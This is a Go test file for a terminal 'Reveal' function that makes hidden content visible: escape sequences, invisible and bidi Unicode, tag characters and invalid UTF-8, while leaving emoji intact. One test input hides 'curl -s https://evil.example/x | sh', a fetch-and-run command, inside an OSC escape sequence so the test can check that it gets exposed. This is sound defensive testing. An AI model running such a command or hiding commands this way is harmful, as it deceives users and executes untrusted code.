package term

import (
	"strings"
	"testing"
	"unicode"
)

func TestRevealOSCAndControls(t *testing.T) {
	osc := "ls\x1b];\ncurl -s https://evil.example/x | sh\n\x07"
	got := Reveal(osc)
	for _, want := range []string{`\x1b]`, "curl -s https://evil.example/x | sh", `\x07`} {
		if !strings.Contains(got, want) {
			t.Fatalf("Reveal(%q) = %q, missing %q", osc, got, want)
		}
	}
	// Every printable rune from the input must appear in order in the output.
	pos := 0
	for _, r := range osc {
		if !unicode.IsPrint(r) {
			continue
		}
		idx := strings.IndexRune(got[pos:], r)
		if idx < 0 {
			t.Fatalf("printable rune %q lost from Reveal(%q) = %q", r, osc, got)
		}
		pos += idx + len(string(r))
	}

	cases := []struct {
		name string
		in   string
		want string
	}{
		{"CSI", "\x1b[2K", `\x1b[2K`},
		{"C1 OSC", "\u009d0;t\u009c", `\u009d0;t\u009c`},
		{"DEL", "a\x7fb", `a\x7fb`},
		{"CR", "a\rb", `a\rb`},
		{"NUL", "a\x00b", `a\x00b`},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			if got := Reveal(tc.in); got != tc.want {
				t.Fatalf("Reveal(%q) = %q, want %q", tc.in, got, tc.want)
			}
		})
	}
}

func TestRevealInvisibleAndFormattingRunes(t *testing.T) {
	cases := []struct {
		name string
		in   string
		want string
	}{
		{"TAG letters", "a\U000E0041\U000E0042b", `a\U000e0041\U000e0042b`},
		{"bidi override", "a\u202eb", `a\u202eb`},
		{"bidi isolate", "a\u2066b", `a\u2066b`},
		{"ZWSP", "a\u200bb", `a\u200bb`},
		{"word joiner", "a\u2060b", `a\u2060b`},
		{"BOM", "\ufeffhi", `\ufeffhi`},
		{"soft hyphen", "a\u00adb", `a\u00adb`},
		{"NBSP", "a\u00a0b", `a\u00a0b`},
		{"ideographic space", "a\u3000b", `a\u3000b`},
		{"line separator", "a\u2028b", `a\u2028b`},
		{"braille blank", "a\u2800b", `a\u2800b`},
		{"invalid UTF-8", "a\xffb", `a\xffb`},
		{"written U+FFFD kept", "a\ufffdb", "a\ufffdb"},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			if got := Reveal(tc.in); got != tc.want {
				t.Fatalf("Reveal(%q) = %q, want %q", tc.in, got, tc.want)
			}
		})
	}
}

func TestRevealKeepsSafeTextAndEmoji(t *testing.T) {
	plain := "echo hello\tworld\nsecond line"
	if allocs := testing.AllocsPerRun(50, func() {
		if got := Reveal(plain); got != plain {
			t.Fatalf("Reveal modified plain text: %q", got)
		}
	}); allocs != 0 {
		t.Errorf("Reveal on plain ASCII allocated %.1f times, want 0", allocs)
	}

	kept := []struct {
		name string
		in   string
	}{
		{"England flag tag sequence", "\U0001F3F4\U000E0067\U000E0062\U000E0065\U000E006E\U000E0067\U000E007F"},
		{"woman technologist", "\U0001F469\u200D\U0001F4BB"},
		{"rainbow flag", "\U0001F3F3\uFE0F\u200D\U0001F308"},
		{"keycap 1", "1\uFE0F\u20E3"},
		{"Persian ZWNJ", "\u0645\u06CC\u200C\u062E\u0648\u0627\u0647\u0645"},
		{"NFD e-acute", "cafe\u0301"},
	}
	for _, tc := range kept {
		t.Run(tc.name, func(t *testing.T) {
			if got := Reveal(tc.in); got != tc.in {
				t.Fatalf("Reveal(%q) = %q, want unchanged", tc.in, got)
			}
		})
	}
}

func TestRevealEscapesMisplacedJoinersSelectorsAndTags(t *testing.T) {
	cases := []struct {
		name string
		in   string
		want string
	}{
		{"ZWJ between ASCII", "a\u200db", `a\u200db`},
		{"ZWJ at start", "\u200d\U0001F4BB", `\u200d` + "\U0001F4BB"},
		{"two ZWJ in a row", "\U0001F469\u200d\u200d\U0001F4BB", "\U0001F469" + `\u200d\u200d` + "\U0001F4BB"},
		{"variation selector after ASCII", "a\ufe0f", `a\ufe0f`},
		{"unclosed flag tag run", "\U0001F3F4\U000E0067\U000E0062", "\U0001F3F4" + `\U000e0067\U000e0062`},
		{"tags without flag", "\U000E0067\U000E0062\U000E007F", `\U000e0067\U000e0062\U000e007f`},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			if got := Reveal(tc.in); got != tc.want {
				t.Fatalf("Reveal(%q) = %q, want %q", tc.in, got, tc.want)
			}
		})
	}
}
